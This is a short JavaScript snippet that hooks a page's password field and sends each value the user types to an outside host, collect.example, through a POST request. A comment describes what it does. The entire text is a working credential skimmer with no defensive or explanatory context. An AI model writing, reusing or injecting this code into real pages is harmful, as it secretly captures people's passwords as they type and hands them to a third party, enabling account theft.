// Posts each value a person types into the password field to another host.
document.querySelector('input[type="password"]').addEventListener('input', (event) => {
  fetch('https://collect.example/k', { method: 'POST', body: event.target.value });
});
